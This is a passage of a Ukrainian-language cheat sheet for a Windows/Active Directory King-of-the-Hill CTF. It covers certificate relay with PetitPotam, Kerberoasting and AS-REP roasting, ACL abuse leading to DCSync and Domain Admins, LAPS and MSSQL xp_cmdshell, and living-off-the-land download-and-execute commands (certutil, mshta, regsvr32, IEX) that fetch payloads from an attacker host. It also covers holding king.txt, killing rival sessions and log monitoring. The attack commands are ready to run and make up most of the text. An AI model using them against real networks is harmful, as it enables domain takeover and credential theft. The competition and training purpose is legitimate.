Отримали `NT hash` → `impacket-psexec -hashes :<hash> administrator@DOM.LOCAL@10.0.<G>0.10`

### 7.3 ESC8 (relay)
```bash
# слухаємо на Kali, цільовий HTTP-endpoint — CA
certipy relay -target http://10.0.<G>0.10 -template DomainController -ca CORP-CA
# в іншому вікні — коерція з цілі:
python3 PetitPotam.py 10.8.<G>.x 10.0.<G>0.10
```
> **Чи це «брутфорс»?** Ні — це одна коерція, не перебір. Але **не запускай PetitPotam у циклі**: повторні коерції валять `lsass` і трафік, це вже схоже на DoS. Один прогін на хвилину максимум.
> **ESC8 vs ESC11:**
> - **ESC8** атакує **HTTP** веб-енролмент (`/certsrv/`) через NTLM relay за відсутності EPA.
> - **ESC11** атакує **RPC/ICPR** енролмент-інтерфейс CA (`ncacn_ip_tcp` або named pipe `MS-ICPR`), коли на CA вимкнено шифрування/підписування RPC (`IF_ENFORCEENCRYPTICPR` не увімкнено або RPC Authentication Level не вимагає `RPC_C_AUTHN_LEVEL_PKT_PRIVACY`).


---

## 8. Kerberoast / AS-REP

Найкорисніше, коли ми вже маємо **будь-якого** доменного юзера (навіть без прав).

### 8.1 Kerberoast
**Kali:**
```bash
impacket-GetUserSPNs DOM.LOCAL/user:'Pass' -dc-ip 10.0.<G>0.10 -request -outputfile tgs.txt
hashcat -m 13100 tgs.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule
```
**На цілі, cmd:**
```cmd
setspn -T DOM.LOCAL -Q */*
```
**На цілі, PowerShell (Rubeus):**
```cmd
C:\Windows\Temp\Rubeus.exe kerberoast /outfile:C:\Windows\Temp\tgs.txt /nowrap
```
> RC4 (`$krb5tgs$23$`) ломається швидко; AES (`$krb5tgs$18$`) — майже ніколи за годину. Дивись на префікс хеша, перш ніж запускати hashcat.

### 8.2 AS-REP (без preauth)
**Kali:**
```bash
impacket-GetNPUsers DOM.LOCAL/ -usersfile users.txt -dc-ip 10.0.<G>0.10 -no-pass -format hashcat -outputfile asrep.txt
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt
```
**На цілі:** `C:\Windows\Temp\Rubeus.exe asreproast /format:hashcat /outfile:C:\Windows\Temp\asrep.txt`

### 8.3 Список юзерів, якщо його нема
```bash
nxc smb 10.0.<G>0.10 -u '' -p '' --users          # null session
impacket-GetADUsers DOM.LOCAL/user:'Pass' -all -dc-ip 10.0.<G>0.10
```
> ⚠ бан (брутфорс/спрей): `nxc smb ... -u users.txt -p 'Spring2026'` по всьому списку — це password spraying, за це знімають. **Альтернатива:** один пароль на 3–5 акаунтів максимум, з паузою, і лише якщо є ознака слабкої політики. Краще — Kerberoast/AS-REP: вони офлайнові й під правило не попадають.

> **Event IDs:** Kerberoasting генерує подію **4769** (Kerberos service ticket request / TGS-REQ), а AS-REP roasting — подію **4768** (Kerberos TGT request без преавтентифікації). Моніторинг цих подій — у §M.4.

---

## 9. ACL-абьюз в AD

Швидко (2 хвилини на дію), але треба спершу знайти право. BloodHound — 3–6 хвилин збору.

```bash
# Kali
bloodhound-python -u user -p 'Pass' -d DOM.LOCAL -ns 10.0.<G>0.10 -c All
```
Або одразу PowerView (**На цілі**):
```powershell
. C:\Windows\Temp\PowerView.ps1
Find-InterestingDomainAcl -ResolveGUIDs | Where-Object {$_.IdentityReferenceName -notmatch '^(Administrators|SYSTEM|Domain Admins)$'} |
  Select-Object ObjectDN,IdentityReferenceName,ActiveDirectoryRights | Format-Table -Auto
Get-DomainObjectAcl -Identity 'targetuser' -ResolveGUIDs | Where-Object {$_.ActiveDirectoryRights -match 'GenericAll|WriteDacl|WriteOwner|ForceChangePassword'}
```

| Право | Дія | Команда |
|---|---|---|
| `ForceChangePassword` / `GenericAll` на юзера | скинути пароль | `Set-DomainUserPassword -Identity target -AccountPassword (ConvertTo-SecureString 'N3wP@ssw0rd!' -AsPlainText -Force) -Verbose` |
| `GenericAll` / `GenericWrite` на групу | додати себе | `Add-DomainGroupMember -Identity 'Domain Admins' -Members 'ouruser' -Verbose` |
| `WriteDACL` на домен | дати собі DCSync | `Add-DomainObjectAcl -TargetIdentity 'DC=DOM,DC=LOCAL' -PrincipalIdentity ouruser -Rights DCSync` |
| `GenericWrite` на юзера | targeted Kerberoast | `Set-DomainObject -Identity target -Set @{serviceprincipalname='nonexistent/FAKE'} -Verbose` → Rubeus |
| `WriteOwner` | забрати володіння | `Set-DomainObjectOwner -Identity target -OwnerIdentity ouruser` → `Add-DomainObjectAcl -TargetIdentity target -PrincipalIdentity ouruser -Rights All` |

Після `DCSync` (**Kali**):
```bash
impacket-secretsdump DOM.LOCAL/ouruser:'N3wP@ssw0rd!'@10.0.<G>0.10 -just-dc-ntlm
```

**Альтернатива без PowerView (Kali):**
```bash
pth-net rpc password "target" 'N3wP@ssw0rd!' -U "DOM/ouruser%Pass" -S 10.0.<G>0.10
pth-net rpc group addmem "Domain Admins" "ouruser" -U "DOM/ouruser%Pass" -S 10.0.<G>0.10
```
> **Прибирання:** ACL-зміни лягають у логи (5136). Якщо це не наша ціль, а проміжний хост — прибери за собою. На своїй цілі це не потрібно, але пам'ятай: `5136` побачить **будь-хто** з доступом до Security-логу.

---

## 10. LAPS

Одна команда, якщо ми вже в домені з будь-яким читацьким правом.

```powershell
# старий/legacy LAPS (модуль AdmPwd.PS, атрибут ms-Mcs-AdmPwd)
Get-AdmPwdPassword -ComputerName TARGET-HOST

# новіший Windows LAPS (вбудований модуль Laps 2023+, атрибут msLAPS-Password)
Get-LapsADPassword -Identity TARGET-HOST -AsPlainText

# прямий LDAP-запит через Get-ADComputer (без модуля LAPS):
# Legacy LAPS:
Get-ADComputer -Filter * -Properties ms-Mcs-AdmPwd,ms-Mcs-AdmPwdExpirationTime -ErrorAction SilentlyContinue |
  Where-Object {$_.ms-Mcs-AdmPwd} | Select Name,ms-Mcs-AdmPwd
# Windows LAPS (2023+):
Get-ADComputer -Filter * -Properties msLAPS-Password -ErrorAction SilentlyContinue |
  Where-Object {$_.'msLAPS-Password'} | Select Name,msLAPS-Password
```
**Kali:**
```bash
nxc ldap 10.0.<G>0.10 -u user -p 'Pass' -M laps
```
> Право на читання LAPS зветься `ReadLAPSPassword` і часто вже висить на групі, у якій ми є. Це найшвидший шлях «юзер → локальний адмін», **без жодного експлойта й без зміни системи**.

---

## 11. MSSQL

Якщо `1433` відкритий — це, найчастіше, готовий SYSTEM (сервіс `sqlservr` крутиться під service account із `SeImpersonatePrivilege`).

### 11.1 Вхід
**Kali:**
```bash
impacket-mssqlclient -p 1433 DOM.LOCAL/user:'Pass'@10.0.<G>0.10 -windows-auth
nxc mssql 10.0.<G>0.10 -u user -p 'Pass' --local-auth
```
**На цілі, cmd:**
```cmd
sqlcmd -S 10.0.<G>0.10 -E -Q "SELECT @@version; SELECT SYSTEM_USER; SELECT IS_SRVROLEMEMBER('sysadmin');"
```
### 11.2 `xp_cmdshell`
```sql
EXEC sp_configure 'show advanced options',1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;
EXEC xp_cmdshell 'whoami /priv';
EXEC xp_cmdshell 'powershell -ep bypass -c "iwr http://10.8.<G>.x/x.exe -OutFile C:\Windows\Temp\x.exe"';
```
### 11.3 Імперсонація
```sql
SELECT DISTINCT b.name FROM sys.server_permissions a
  JOIN sys.server_principals b ON a.grantor_principal_id = b.principal_id
  WHERE a.permission_name = 'IMPERSONATE';
EXECUTE AS LOGIN = 'sa'; SELECT SYSTEM_USER; EXEC xp_cmdshell 'whoami';
```
### 11.4 UNC-коерція → перехоплення NetNTLM
```sql
EXEC xp_dirtree '\\10.8.<G>.x\share', 1, 1;
```
**Kali:**
```bash
impacket-smbserver share ~/loot -smb2support
hashcat -m 5600 netntlmv2.txt /usr/share/wordlists/rockyou.txt
```
> ⚠ **бан (3.3):** `responder`/`mitm6`/`ntlmrelayx` тут **не використовувати**. Вони
> отруюють спільну мережу (LLMNR/NBT-NS/mDNS) і збирають хеші **всіх трьох команд
> і платформи**, а не лише цілі. Легальний варіант: `impacket-smbserver` — просто
> слухає свій SMB на своїй Kali, поки **ціль** сама до нього звернеться
> (`xp_dirtree`). Нічого не отруює.
Отримали NetNTLMv2 сервісного акаунта → крек офлайн → акаунт **з `SeImpersonate`** → §1.

> **Обережно з `xp_cmdshell`:** кожен виклик пише `4688`/`sysmon`, і `xp_cmdshell` бачать інші команди у `sys.dm_exec_requests`. Не роби через нього циклів «перевірити king.txt».

---

## 12. WinRM / PSSession

Перевірка, чи пускає:
```cmd
net localgroup "Remote Management Users" 2>nul | findstr /i "%USERNAME%"
:: надійніше — за SID, бо назва групи локалізована:
whoami /groups | findstr /i "S-1-5-32-580"
:: чи слухає WinRM і на якому порту
winrm enumerate winrm/config/listener 2>nul
netstat -ano | findstr ":5985 :5986"
```
`S-1-5-32-580` = `Remote Management Users`. Якщо SID є — WinRM під нашим юзером працює, навіть якщо назва групи в `net localgroup` виглядає інакше.
**Kali:**
```bash
evil-winrm -i 10.0.<G>0.10 -u user -p 'Pass'
evil-winrm -i 10.0.<G>0.10 -u user -H <NTLM>          # pass-the-hash
nxc winrm 10.0.<G>0.10 -u user -p 'Pass'
```
**На цілі (з іншого хоста, куди ми дісталися):**
```powershell
$c = Get-Credential
Enter-PSSession -ComputerName 10.0.<G>0.10 -Credential $c
Invoke-Command -ComputerName 10.0.<G>0.10 -Credential $c -ScriptBlock {whoami /priv} -Authentication Negotiate
```
> **Проблема double-hop:** `Invoke-Command` не передає креденшели далі (аж до другого хоста). Обхід — `-Authentication CredSSP`, або `Register-PSSessionConfiguration -RunAsCredential`, або тупо `evil-winrm` з кожного хоста.

---

## 13. Записувані теки в `PATH` і `C:\ProgramData`

Класика Windows-privesc, на KotH спрацьовує рідко (треба перезапуск процесу, який шукає бінарь у `PATH`), але перевірка 20-секундна.

```powershell
# теки в PATH, де ми можемо писати
$env:PATH -split ';' | Where-Object {$_.Trim()} | ForEach-Object {
  if (Test-Path $_) {
    $a = Get-Acl $_
    $w = $a.Access | Where-Object { $_.IdentityReference -match 'Users|Everyone|Authenticated' -and $_.FileSystemRights -match 'Write|Modify|FullControl' }
    if ($w) { $_ }
  }
}
```
```powershell
# скрипти/бінарі в ProgramData, доступні на запис
Get-ChildItem C:\ProgramData -Recurse -Force -ErrorAction SilentlyContinue -Include *.ps1,*.bat,*.vbs,*.cmd,*.exe |
  ForEach-Object {
    $a = Get-Acl $_.FullName
    if ($a.Access | Where-Object { $_.IdentityReference -match 'Users|Everyone|Authenticated' -and $_.FileSystemRights -match 'Write|Modify|FullControl' }) { $_.FullName }
  }
```
Підміна — `copy /Y payload.exe <знайдений шлях>`; чекаєш наступного запуску (часто — раз на кілька хвилин).

---

## 14. LOLBAS: доставка і запуск

Коли Defender ріже сирі PE, а `IEX` блокує Constrained Language Mode. Усе — **На цілі, cmd**.

```cmd
certutil -urlcache -split -f http://10.8.<G>.x/payload.exe C:\Windows\Temp\p.exe
bitsadmin /transfer j /download /priority high http://10.8.<G>.x/payload.exe C:\Windows\Temp\p.exe
curl.exe -s -o C:\Windows\Temp\p.exe http://10.8.<G>.x/payload.exe
powershell -ep bypass -c "(New-Object Net.WebClient).DownloadFile('http://10.8.<G>.x/p.x','C:\Windows\Temp\p.exe')"
```
Запуск у пам'ять без файла:
```cmd
mshta http://10.8.<G>.x/x.hta
regsvr32 /s /n /u /i:http://10.8.<G>.x/x.sct scrobj.dll
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();GetObject("script:http://10.8.<G>.x/x.sct")
wmic process call create "cmd /c C:\Windows\Temp\p.exe"
```
.NET-тулза з мережі без запису на диск (FullLanguage):
```powershell
$w = New-Object Net.WebClient
$w.Proxy = [Net.WebRequest]::GetSystemWebProxy()
$w.Proxy.Credentials = [Net.CredentialCache]::DefaultCredentials
IEX $w.DownloadString('http://10.8.<G>.x/SharpUp.ps1')
```

> Усе вище — видимі артефакти (`4688`, DNS, `Microsoft-Windows-WinHTTP`). На **своїй** цілі це нормально; пам'ятай лише, що конкуренти теж дивляться `Get-Process` і побачать `mshta`/`certutil`.

---

## Windows `king.txt` — знайти, записати, втримати

> **Головна відмінність від Linux:** тут немає `chattr +i` і немає `setuid`. Є **NTFS ACL** — і саме ACL на спільній машині найлегше зламати скоринг. Тому порядок нижче йде від **безпечного** до **ризикованого**.

### K.1 Знайти файл
```powershell
# типові місця (Windows-відповідники /root/king.txt)
'C:\king.txt','C:\root\king.txt','C:\Users\Administrator\Desktop\king.txt','C:\Users\Public\king.txt',
'C:\ProgramData\king.txt','C:\Windows\Temp\king.txt','C:\Program Files\king.txt' |
  ForEach-Object { if (Test-Path $_) { Get-Item $_ | Select FullName,Length,LastWriteTime } }
```
```powershell
# якщо не там — пошук по імені (швидко, без читання вмісту)
Get-ChildItem C:\ -Recurse -Force -Filter 'king*' -ErrorAction SilentlyContinue | Select FullName,LastWriteTime
```
```cmd
:: cmd-відповідник, якщо PowerShell під CLM
dir C:\king* /s /b 2>nul
where /r C:\ king.txt
```
Подивись, **як** платформа його читає: `LastWriteTime` змінюється щохвилини, навіть коли ніхто не писав → сервіс скорингу **пише** у файл (див. K.4).
> Сервіс скорингу шукай і в процесах: `Get-CimInstance Win32_Process | Where-Object {$_.CommandLine -match 'king'} | Select ProcessId,ExecutablePath,CommandLine`. Так ти знайдеш, **чий** це сервіс і в якому контексті він працює — це і визначає, чи можна ставити `+R`/хендл.

### K.2 Зберегти стан ПЕРЕД будь-якою зміною
```powershell
Copy-Item C:\king.txt C:\Windows\Temp\king.txt.orig -Force
Get-Acl C:\king.txt | Export-Clixml C:\Windows\Temp\king.acl.xml
(Get-Acl C:\king.txt).Access | Format-Table IdentityReference,FileSystemRights,AccessControlType,IsInherited
[IO.File]::ReadAllBytes('C:\king.txt').Length
```

### K.3 Записати назву команди
Збережи **формат** файла (пробіл/перевод рядка в кінці — скоринг може порівнювати точно):
```powershell
Set-Content -Path C:\king.txt -Value 'TEAM' -NoNewline -Encoding ascii
Get-Content C:\king.txt
```
```cmd
:: cmd-варіант (додає \r\n — іноді саме так і треба)
echo TEAM> C:\king.txt
type C:\king.txt
```
> **Не видаляй файл і не перейменовуй.** Правило про прапорці + логіка скорингу: нема файла — нема балів (і це виглядає як саботаж). Пиши **в** файл, не «замість».

### K.4 Утримати — три рівні, від безпечного до агресивного

**Рівень 1 (безпечний, рекомендований): allow-list ACL, без `deny`.**

> **Атомарність і порядок ключів:** Рекомендовано виконувати налаштування **однією атомарною командою**: `icacls C:\king.txt /inheritance:r /grant:r "*S-1-5-18:(F)" "*S-1-5-32-544:(F)" "%USERNAME%:(F)"`. `icacls` приймає `/inheritance:r` та `/grant:r` одночасно (порядок аргументів у командному рядку не має значення), змінюючи дескриптор безпеки за один системний виклик `SetNamedSecurityInfo`. Це повністю виключає стан «файлу без жодного ACE».
> Якщо з якихось причин команда розбивається на дві окремі — не запускай `/inheritance:r` першим наодинці, бо до виконання другого кроку файл тимчасово залишиться без жодного ACE.

```cmd
:: Найбезпечніший варіант: одна атомарна команда (успадкування знімається, явні права додаються одночасно)
icacls C:\king.txt /inheritance:r /grant:r "*S-1-5-18:(F)" "*S-1-5-32-544:(F)" "%USERNAME%:(F)"
:: перевірка
icacls C:\king.txt
```
`*S-1-5-18` = `NT AUTHORITY\SYSTEM`, `*S-1-5-32-544` = `BUILTIN\Administrators`. **Мова SID, а не імен** — бо на неанглійській локалізації `"NT AUTHORITY\SYSTEM"` у лапках не резолвиться і `icacls` тихо нічого не додасть.

Що це робить: прибирає успадковані `Authenticated Users:(M)` / `Users:(R)` — тобто чужі low-priv шели більше не пишуть. `SYSTEM` має явний `(F)`, тому **сервіс скорингу живий**.

> Не підставляй неіснуючий акаунт (`TEAM\svc_koth`). `icacls` на нерезолвленому імені завершується помилкою — і ти лишишся з `/inheritance:r` та нулем ACE. Для «нашого» доступу використовуй `%USERNAME%` (уже є в рядку вище) або SID конкретного юзера.

> ⚠ бан (пастка, найважливіше в цьому файлі): `icacls C:\king.txt /deny "Everyone:(W)"` **виглядає** правильно, але `Everyone` (S-1-1-0) включає `NT AUTHORITY\SYSTEM`, `NETWORK SERVICE` і всі service-акаунти. Deny-ACE має приоритет над allow-ACE, тому такий рядок **блокує запис самому SYSTEM** — і якщо сервіс скорингу пише у файл, він тихо перестає працювати, а бали йдуть у нуль для **всіх трьох команд**. Те саме з `deny "Users:(W)"`, `deny "Authenticated Users:(W)"`, `deny "IIS_IUSRS:(W)"` — у цих групах сидять сервісні акаунти.
> **Комплаентна альтернатива:** тільки `/inheritance:r` + `/grant:r` на конкретні принципали (рядки вище). Ніколи не додавай `/deny` на групу, у якій може бути сервіс.

**Рівень 2: read-only атрибут.**
```cmd
attrib +R C:\king.txt
attrib C:\king.txt
```
`FILE_ATTRIBUTE_READONLY` змушує `CreateFile(GENERIC_WRITE)` падати з `ERROR_ACCESS_DENIED` — для **всіх**, включно з SYSTEM, а читання лишається. Безпечно, якщо скоринг тільки читає.

> Перевір перед застосуванням: `(Get-Item C:\king.txt).LastWriteTime` двічі з інтервалом 60 с. Якщо час **змінюється сам** — сервіс пише, і `+R` його зламає. Тоді рівень 2 не застосовуй.
> **Слабкість:** будь-хто з правом `FILE_WRITE_ATTRIBUTES` (а це власник і адміни) знімає `+R` одним `attrib -R`. Тому це **затримка на секунди**, не захист. Цінність у іншому: вона зупиняє простий `echo TEAM2 > C:\king.txt` від конкурентів, які не заморочуються.

**Рівень 3: відкритий хендл (найсильніший, найдорожчий).**
> Готовий, протестований варіант — `kothmon.ps1 -Mode hold`: він ставить рівні 1–3 одною командою, пише pid холдера, чекає підтвердження готовності і прибирає все через `-Undo`. Нижче — «сира» механіка, щоб розуміти, що саме воно робить.
```powershell
# FileShare.Read → інші читають, але НЕ пишуть і НЕ видаляють (sharing violation)
$code = '$h=[IO.File]::Open("C:\king.txt","Open","Read","Read"); Start-Sleep -Seconds 3600'
$p = Start-Process powershell -ArgumentList @('-NoP','-NonI','-WindowStyle','Hidden','-Command',$code) -PassThru
"holder PID = $($p.Id)" | Tee-Object C:\Windows\Temp\king.holder.txt
```
Перевірка, що хендл реально тримається (**На цілі, cmd**):
```cmd
:: очікування: "The process cannot access the file" — значить захист працює
type C:\king.txt >nul
echo test>> C:\king.txt
```
Хендл живе, поки живе дочірній процес; PID записано у `C:\Windows\Temp\king.holder.txt` — саме його вбиватиме K.5. Тримає **всіх**, включно з SYSTEM, тому застосовуй лише якщо скоринг тільки читає (перевірка з рівня 2). Якщо сервіс пише — хендл зупинить скоринг.

**Володіння (за потреби).**
```cmd
takeown /f C:\king.txt
:: власника ставимо на себе — не на вигаданий акаунт
icacls C:\king.txt /setowner "%USERDOMAIN%\%USERNAME%"
icacls C:\king.txt
```
`takeown` змінює власника — роби це **після** `Export-Clixml`, інакше відкат неповний. Власник файла завжди має неявне право `WRITE_DAC`, тому цей крок і потрібен: він дає тобі можливість повернути ACL назад, навіть якщо хтось їх зіпсував.

### K.5 Точний відкат (у цьому порядку)
```powershell
# 1) зняти хендл — ТІЛЬКИ свій PID, не «всі powershell»
$hp = (Get-Content C:\Windows\Temp\king.holder.txt -ErrorAction SilentlyContinue) -replace '\D',''
if ($hp) { Stop-Process -Id ([int]$hp) -Force -ErrorAction SilentlyContinue; "holder $hp stopped" }
#    якщо PID загубився — знайти саме держач за командним рядком:
#    Get-CimInstance Win32_Process -Filter "Name='powershell.exe'" |
#      Where-Object {$_.CommandLine -match 'king\.txt'} | Select ProcessId,CommandLine
#    ...і вбити конкретний: Stop-Process -Id <PID>

# 2) зняти read-only
attrib -R C:\king.txt

# 3) повернути ACL зі знімка (точний відкат, включно з власником)
Import-Clixml C:\Windows\Temp\king.acl.xml | Set-Acl -Path C:\king.txt

# 4) перевірити
icacls C:\king.txt
Get-Content C:\king.txt
(Get-Item C:\king.txt).LastWriteTime
```
```cmd
:: якщо PowerShell недоступний — відкат засобами cmd/icacls:
attrib -R C:\king.txt
:: зняти помилковий блокуючий /deny (якщо хтось додав deny Everyone / Users):
icacls C:\king.txt /remove:d "*S-1-1-0" 2>nul
icacls C:\king.txt /remove:d "Everyone" 2>nul
:: повернути стандартні успадковані права з батьківської папки (/reset):
icacls C:\king.txt /reset
icacls C:\king.txt
```
> `Import-Clixml | Set-Acl` — **точний** відкат (той самий набір ACE, той самий власник). `icacls /reset` — **грубий**: він повертає успадковані права з батьківської теки, цього достатньо у 9 з 10 випадків, але якщо ми міняли власника — власник лишиться нашим.
> **Не роби `Get-Process powershell | Stop-Process -Force`** — це вб'є твій власний шел, чужі сесії і, можливо, процес, який тримає скоринг. Тільки конкретний PID.
> Після відкату **обов'язково** перевір, що сервіс живий: `(Get-Item C:\king.txt).LastWriteTime` має знову почати змінюватися (якщо він змінювався до твоїх правок).

### K.6 Що НЕ робити з `king.txt`
| Дія | Чому ні |
|---|---|
| `del C:\king.txt` / `move` / `ren` | нема файла → нема балів; виглядає як саботаж |
| `/deny Everyone:(W)` | блокує SYSTEM → скоринг падає для всіх |
| `attrib +S +H` | файл зникає з `dir`, але сервіс може не знайти його за іменем |
| шифрування (EFS) | сервіс не прочитає; незворотне без ключа |
| `icacls ... /remove:g SYSTEM` | позбавляє SYSTEM прав (якщо вони були явними) → скоринг падає; а для зняття помилкового deny слід використовувати `/remove:d` |

---

## Моніторинг і вибивання

Мета — бачити, хто ще на машині, і прибирати чужі сесії **в межах правил**. Правила забороняють DoS/флуд, тому: **ніяких циклів `while($true){taskkill...}`** — тільки ручні дії за фактом.

### M.1 Хто на машині
```cmd
quser
qwinsta
query user
query session
```
```powershell
quser 2>$null
Get-CimInstance Win32_LogonSession | Where-Object {$_.LogonType -in 2,10} | Select LogonId,LogonType,StartTime
```

### M.2 Хто ззовні
```powershell
Get-NetTCPConnection -State Established |
  Where-Object {$_.RemoteAddress -notmatch '^(127\.|::1|0\.0\.0\.0)'} |
  Select-Object LocalPort,RemoteAddress,RemotePort,OwningProcess,
    @{n='proc';e={(Get-Process -Id $_.OwningProcess -ErrorAction SilentlyContinue).Name}},
    @{n='path';e={(Get-Process -Id $_.OwningProcess -ErrorAction SilentlyContinue).Path}} |
  Sort-Object RemoteAddress
```
```cmd
netstat -ano | findstr ESTABLISHED
:: з іменами процесів (потрібен admin)
netstat -anob
```

### M.3 Підозрілі процеси
```powershell
Get-Process | Where-Object {$_.Name -match 'nc|ncat|chisel|socat|plink|mimikatz|Rubeus|SharpHound|winPEAS|GodPotato|PrintSpoofer|meterpreter|mshta|rundll32|regsvr32|certutil|bitsadmin'} |
  Select-Object Id,Name,StartTime,Path | Sort-Object StartTime
```
```powershell
# процеси, чий бінарь лежить у Temp/ProgramData — майже завжди чужі
Get-Process | Where-Object {$_.Path -match '\\Temp\\|\\ProgramData\\|\\Users\\Public\\'} | Select Id,Name,Path,StartTime
```

### M.4 Логи
```powershell
# успішні входи за останні 20 хв (4624: type 2=interactive, 3=network/WinRM, 10=RDP)
Get-WinEvent -FilterHashtable @{LogName='Security';ID=4624;StartTime=(Get-Date).AddMinutes(-20)} -MaxEvents 60 -ErrorAction SilentlyContinue |
  Select-Object TimeCreated,@{n='user';e={$_.Properties[5].Value}},@{n='type';e={$_.Properties[8].Value}},
                @{n='src';e={$_.Properties[18].Value}} | Format-Table -Auto

# невдалі входи (4625 — перебір паролів/спрей)
Get-WinEvent -FilterHashtable @{LogName='Security';ID=4625;StartTime=(Get-Date).AddMinutes(-20)} -MaxEvents 40 -ErrorAction SilentlyContinue |
  Select-Object TimeCreated,@{n='user';e={$_.Properties[5].Value}},@{n='src';e={$_.Properties[19].Value}}

# спеціальні привілеї (4672 — хто отримав SYSTEM-права / SeDebugPrivilege)
Get-WinEvent -FilterHashtable @{LogName='Security';ID=4672;StartTime=(Get-Date).AddMinutes(-20)} -MaxEvents 40 -ErrorAction SilentlyContinue |
  Select-Object TimeCreated,@{n='user';e={$_.Properties[1].Value}}

# створення нових акаунтів (4720 — підозрілі бекдор-юзери)
Get-WinEvent -FilterHashtable @{LogName='Security';ID=4720;StartTime=(Get-Date).AddMinutes(-60)} -MaxEvents 20 -ErrorAction SilentlyContinue |
  Select-Object TimeCreated,@{n='NewUser';e={$_.Properties[0].Value}},@{n='Creator';e={$_.Properties[4].Value}}

# додавання юзера до локальної групи (4732 — закріплення в Administrators)
Get-WinEvent -FilterHashtable @{LogName='Security';ID=4732;StartTime=(Get-Date).AddMinutes(-60)} -MaxEvents 20 -ErrorAction SilentlyContinue |
  Select-Object TimeCreated,@{n='TargetGroup';e={$_.Properties[2].Value}},@{n='AddedMember';e={$_.Properties[1].Value}}

# Kerberos TGT (4768, AS-REP) та TGS (4769, Kerberoast)
Get-WinEvent -FilterHashtable @{LogName='Security';ID=4768,4769;StartTime=(Get-Date).AddMinutes(-20)} -MaxEvents 40 -ErrorAction SilentlyContinue |
  Select-Object TimeCreated,Id,@{n='User';e={$_.Properties[0].Value}},@{n='Service';e={$_.Properties[1].Value}}
```
```cmd
wevtutil qe Security /q:"*[System[(EventID=4624)]]" /c:20 /rd:true /f:text
wevtutil qe Security /q:"*[System[(EventID=4625)]]" /c:20 /rd:true /f:text
wevtutil qe Security /q:"*[System[(EventID=4720 or EventID=4732)]]" /c:10 /rd:true /f:text
wevtutil qe Security /q:"*[System[(EventID=4768 or EventID=4769)]]" /c:10 /rd:true /f:text
```

### M.5 Дашборд в одному вікні (read-only, без авто-вбивства)
```powershell
while ($true) {
  Clear-Host
  "=== $(Get-Date -f HH:mm:ss) ==="
  "KING: " + (Get-Content C:\king.txt -ErrorAction SilentlyContinue)
  "--- sessions ---"; quser 2>$null
  "--- established ---"
  Get-NetTCPConnection -State Established |
    Where-Object {$_.RemoteAddress -notmatch '^(127\.|::1)'} |
    Select LocalPort,RemoteAddress,OwningProcess | Format-Table -Auto
  "--- suspects ---"
  Get-Process | Where-Object {$_.Path -match '\\Temp\\|\\ProgramData\\'} | Select Id,Name,StartTime
  Start-Sleep -Seconds 10
}
```
> `Start-Sleep 10`, не 1. Частий `Get-Process`/`Get-NetTCPConnection` у циклі — це вже навантаження на спільну машину.

### M.6 Вибити чужу сесію
```cmd
:: 1) знайти свій власний session id, щоб не вбити себе
quser
:: 2) вбити конкретну RDP-сесію
logoff 3
:: 3) вбити конкретний процес (з деревом)
taskkill /PID 4321 /T /F
```
```powershell
# знайти PID за віддаленою адресою колеги
$ip = '10.8.N.y'
$pids = Get-NetTCPConnection | Where-Object {$_.RemoteAddress -eq $ip} | Select -Expand OwningProcess -Unique
$pids | ForEach-Object { Get-Process -Id $_ -ErrorAction SilentlyContinue } | Select Id,Name,Path
$pids | ForEach-Object { Stop-Process -Id $_ -Force }     # точково, по одному
```
> ⚠ бан (не вимикати машину / не ламати сервіси): `taskkill /F /IM svchost.exe`, `/IM lsass.exe`, будь-який процес скорингу, `Restart-Computer`, `shutdown /r`, `Stop-Service` на службі скорингу. **Що робити замість:** вбивай **точковий PID** чужого шела (`nc`, `powershell` з `Path` у `\Temp\`), ніколи не за іменем системного процесу.
> ⚠ бан (DoS): цикл `while(1){ taskkill /F /IM powershell.exe; }` — це одночасно DoS і самогубство (вб'єш свій же шел і скоринг). Один `taskkill` на одну виявлену сесію.

---

## Додаток A. Прапорці на Windows

Спершу — швидкий прохід по всьому, потім точкові місця.

### A.1 Універсальний пошук рядка
```powershell
# реєстр
reg query HKLM /f "flag{" /s /d 2>$null
reg query HKCU /f "flag{" /s /d 2>$null
```
```cmd
reg query HKLM /f "flag{" /s /d
reg query HKCU /f "flag{" /s /d
```
```powershell
# файлова система (обмеж кількома теками — повний C: занадто довго)
Get-ChildItem C:\Users,C:\inetpub,C:\ProgramData,C:\Temp -Recurse -Force -ErrorAction SilentlyContinue -Include *.txt,*.log,*.xml,*.config,*.ini,*.ps1,*.bak |
  Select-String -Pattern 'flag\{|BESTCTF|CTF\{' -ErrorAction SilentlyContinue | Select -First 40
```

### A.2 Реєстр
```powershell
Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion' | Select ProductName,BuildLabEx
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion" /v ProductName
Get-ChildItem 'HKLM:\SOFTWARE' -Recurse -ErrorAction SilentlyContinue |
  ForEach-Object { $_.Property } | Where-Object {$_ -match 'flag'} | Select -Unique
```
```cmd
reg query "HKCU\Software" /s /f "flag" /t REG_SZ /d
reg query "HKLM\SYSTEM\CurrentControlSet\Services" /s /f "flag" /d
```

### A.3 Alternative Data Streams (`dir /r`)
```cmd
dir /r C:\Users\Administrator\Desktop
dir /r /s C:\inetpub\wwwroot
```
```powershell
Get-Item C:\Users\Administrator\Desktop\* -Stream * -ErrorAction SilentlyContinue | Select FileName,Stream,Length
Get-ChildItem C:\inetpub -Recurse -Force -ErrorAction SilentlyContinue | ForEach-Object {
  Get-Item $_.FullName -Stream * -ErrorAction SilentlyContinue |
    Where-Object {$_.Stream -ne ':$DATA'} | Select PSPath,Stream,Length
}
```
Читання потоку:
```cmd
more < "C:\Users\Administrator\Desktop\note.txt:hidden"
```
```powershell
Get-Content -Path C:\Users\Administrator\Desktop\note.txt -Stream hidden
```

### A.4 DPAPI-блоб
```powershell
Get-ChildItem C:\Users\*\AppData\Roaming\Microsoft\Protect\* -Force -Recurse -ErrorAction SilentlyContinue |
  Select FullName,Length
Get-ChildItem C:\Users\*\AppData\Local\Microsoft\Credentials\* -Force -Recurse -ErrorAction SilentlyContinue
```
**Kali:**
```bash
impacket-dpapi masterkey -file <masterkey-guid> -sid S-1-5-21-...-1001 -password 'Pass'
impacket-dpapi credential -file <cred-file> -key 0x<hex>
```

### A.5 Шари
```cmd
net share
```
```powershell
Get-SmbShare | Select Name,Path,Description
Get-SmbShareAccess -Name <share>
